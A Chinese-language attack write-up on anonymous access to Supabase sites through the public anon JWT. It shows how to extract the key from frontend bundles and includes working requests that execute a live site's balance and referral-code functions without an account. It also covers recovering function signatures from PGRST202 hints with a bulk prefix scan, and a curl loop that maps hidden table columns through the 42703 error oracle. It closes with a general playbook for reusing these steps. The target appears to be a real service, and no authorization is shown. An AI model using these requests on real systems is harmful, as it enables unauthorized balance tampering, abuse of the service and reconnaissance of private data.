# Supabase anon JWT 下的三条零鉴权面：函数级 EXECUTE 漏配 + PGRST202 签名 oracle + 42703 列名 oracle

## 一、适用面

Supabase 站点的前端 bundle 通常硬编码公共 anon JWT（payload：`iss=supabase, ref=<REF>, role=anon, exp=<远期>`）。只要同时带上 `apikey` 与 `Authorization: Bearer <anon JWT>`，非预期者就能直连 PostgREST。此时除表级 RLS 枚举外，还有三条常被忽视的面：

| # | 面 | 现象 |
|---|---|---|
| 1 | **函数级 EXECUTE 漏配** | `POST /rest/v1/rpc/<敏感函数>` 返回 200 并真实执行（PostgREST 默认给 public schema 函数 anon EXECUTE，开发者忘 REVOKE 就中招） |
| 2 | **PGRST202 函数签名 oracle** | `POST /rest/v1/rpc/<不存在名>` 的 `hint` 回显最相近真实函数名；错形参名的 `details` 回显具体参数名 |
| 3 | **42703 列名 oracle** | 列名校验先于表权限判定：`GET /rest/v1/<被拒读表>?select=zzz` 返回 `42703` 而非 `42501`，可还原敏感表列结构 |

## 二、前置条件

- 零账号、零凭据，只需前端 chunk 里的 anon JWT。
- `curl --noproxy '*'` 直连 `https://<REF>.supabase.co`（走本机 mitm 代理会拿到改写/失败的响应）。
- 请求串行间隔 ≥1.5s。

```bash
grep -oE 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9[A-Za-z0-9._-]+' *.js   # role 应为 anon
SB=https://<REF>.supabase.co; ANON='<anon JWT>'
AH=(-H "apikey: $ANON" -H "Authorization: Bearer $ANON" -H 'Content-Type: application/json')
```

## 三、复现步骤

### 步骤 1：匿名执行余额类函数（核心判据）

```http
POST /rest/v1/rpc/update_user_balance HTTP/1.1
Host: <REF>.supabase.co
apikey: <anon JWT>
Authorization: Bearer <anon JWT>
Content-Type: application/json

{"delta":1,"user_id":1}
```

响应：`HTTP 200` / `[]`

> `[]` 表示函数返回空集，但**200 本身即说明 anon 对该 SECURITY DEFINER 函数有 EXECUTE 权限**（若已 REVOKE，会是 401 + `42501`）。行级影响需用真实存在的 user_id 复测，未观测到变化时不要宣称「已篡改余额」。

### 步骤 2：匿名执行会产出新数据的函数（证明真实执行，不是空放行）

```http
POST /rest/v1/rpc/generate_referral_code HTTP/1.1
...
{ }
```

响应：`HTTP 200` / `"REF2D5DD4"`，再次调用返回 `"REF845C3F"` —— 每次不同 ⇒ 函数真实运行、可无限生成。

### 步骤 3：对照组（排除「所有 RPC 一律放行」）

```http
POST /rest/v1/rpc/claim_festival_campaign
{"p_campaign_id":1,"p_user_id":null}
```

```text
HTTP 401
{"code":"42501","message":"permission denied for function claim_festival_campaign"}
```

同理 `POST /rest/v1/rpc/claim_gpt365_pro20 {"p_order_id":14645,"p_override":false}` → `401` `42501`。

> **对照组不可省**：没有对照组，就无法区分「该函数确实漏配」与「整个 schema 都不设 EXECUTE 权限控制」。

### 步骤 4：PGRST202 函数签名 oracle

```http
POST /rest/v1/rpc/claim_zz
{ }
```

```json
{"code":"PGRST202",
 "details":"Searched for the function public.claim_zz without parameters or with a single unnamed json/jsonb parameter, but no matches were found in the schema cache.",
 "hint":"Perhaps you meant to call the function public.claim_gpt365_pro20",
 "message":"Could not find the function public.claim_zz without parameters in the schema cache"}
```

换错形参名（如 `{"p_user_id":null}`）时 `details` 回显 `with parameter p_user_id ... no matches`，`hint` 给出完整签名 `claim_gpt365_pro20(p_order_id, p_override)`。

按前缀批量扫描（`claim_/create_/update_/generate_/reserve_/release_/confirm_/complete_/admin_/get_/list_/issue_/redeem_/use_/pay_/mark_/refund_/delete_/check_/validate_/verify_/set_/add_/deduct_/credit_/debit_/transfer_/withdraw_/grant_/revoke_/approve_/reject_/submit_/process_/handle_/sync_/refresh_`）即可命中诸如：

```text
update_user_balance(delta, user_id)
generate_referral_code()
get_cdk_stats()
create_grok_order(p_grok_user_id, p_order_number, p_plan_id, p_user_id)
claim_festival_campaign(p_campaign_id, p_user_id)
claim_gpt365_pro20(p_order_id, p_override)
claim_pro5x_recharge(p_order_id, p_override)
release_grok_card(p_card_id)
recall_daily_cap / confirm_recall_not_sent
```

### 步骤 5：42703 列名 oracle（越过 42501 边界）

```http
GET /rest/v1/renewal_vouchers?select=zzz&limit=1
```

```json
{"code":"42703","message":"column renewal_vouchers.zzz does not exist"}
```

逐列结果：存在列 → `401 42501 permission denied for table renewal_vouchers`；不存在列 → `400 42703`。

```bash
for c in id code user_id created_at expires_at voucher_code card_code is_used used status plan_id; do
  printf '%s ' "$c"
  curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' \
    "$SB/rest/v1/renewal_vouchers?select=$c&limit=1" "${AH[@]}"; sleep 1
done
```

本例测绘结果：存在 `id / code / user_id / created_at / expires_at`；不存在 `voucher_code / card_code / is_used / used / used_at / used_by / status / plan_id / batch_id / order_id / quantity / amount`。`users` 表确认列 `id / email / balance / referral_code / referred_by / password_hash / username / created_at / updated_at / last_login_at`，**无** `role / is_admin / is_super / is_staff / admin_level` ⇒ 后台角色判定不在用户表，来自服务端环境变量或白名单。

## 四、坑与边界（不超卖）

1. **表级 GET 200 ≠ 有数据**：必须带 `-H 'Prefer: count=exact' -H 'Range: 0-0'` 看 `content-range`；`*/0` 表示 RLS 全过滤，实际 0 行。本例 20 张表 GET 200 但均为 `*/0`，仅公开目录类（plans/promotions）真有数据。
2. **写面**：本例 30 张表的 INSERT 全被拦（16 张 `42501 RLS policy violation`、14 张 `42501 permission denied for table`）。
3. **`update_user_balance` 返回 `[]` 不等于改了余额**：`user_id=1` 可能不存在或函数内静默；要宣称写入生效必须用自建真实 user_id 复测并读回余额。
4. **`/rest/v1/` 的 OpenAPI 文档需 service_role**（401）；storage 桶 `object/list` 多返回 `[]`。
5. **函数名确认存在后 `{}` 仍报 PGRST202** 是签名不匹配，不是函数不存在 —— 必须补齐精确形参名。
6. 本例未取得 service_role 密钥、未读到任何用户/订单/兑换凭证数据。

## 五、判据速查

| 观察 | 结论 |
|---|---|
| `POST /rpc/<敏感函数>` → 200 且有可观测副作用 | 函数级 EXECUTE 漏配（漏洞成立） |
| `POST /rpc/<同族函数>` → 401 + `42501` | 已 REVOKE（正常），用于对照 |
| 404 `PGRST202` + `hint` | 函数不存在，但泄真实函数名（信息面） |
| 400 `42703` | 列不存在，但证明该表存在（越过 42501 边界） |
| GET 表 200 但 `content-range: */0` | RLS 全过滤，无数据可读 |
| 401 `PGRST202` 与 401 混看 | 注意区分 HTTP 401（权限）与 404（不存在） |

## 六、推广打法

1. 拿到 anon JWT 后**第一件事不是枚举表，而是枚举函数** —— 函数级权限最容易被漏配，且 SECURITY DEFINER 函数常直接操作余额/订单/发卡。
2. 用 PGRST202 hint 做「前缀扫描 → 猜参 → 补参」三步，把函数清单变成可调用的候选列表。
3. 每个候选函数都做**三态判定**：200（漏配）/ 401+42501（已 REVOKE）/ 404+PGRST202（不存在）。
4. 对 200 的函数必须找到「可观测副作用」（新生成的码、新行、变更后的余额），否则不能排除空放行。
5. 对被 42501 拒掉的表继续用 42703 测绘列，为后续找 INSERT/UPDATE 面做准备。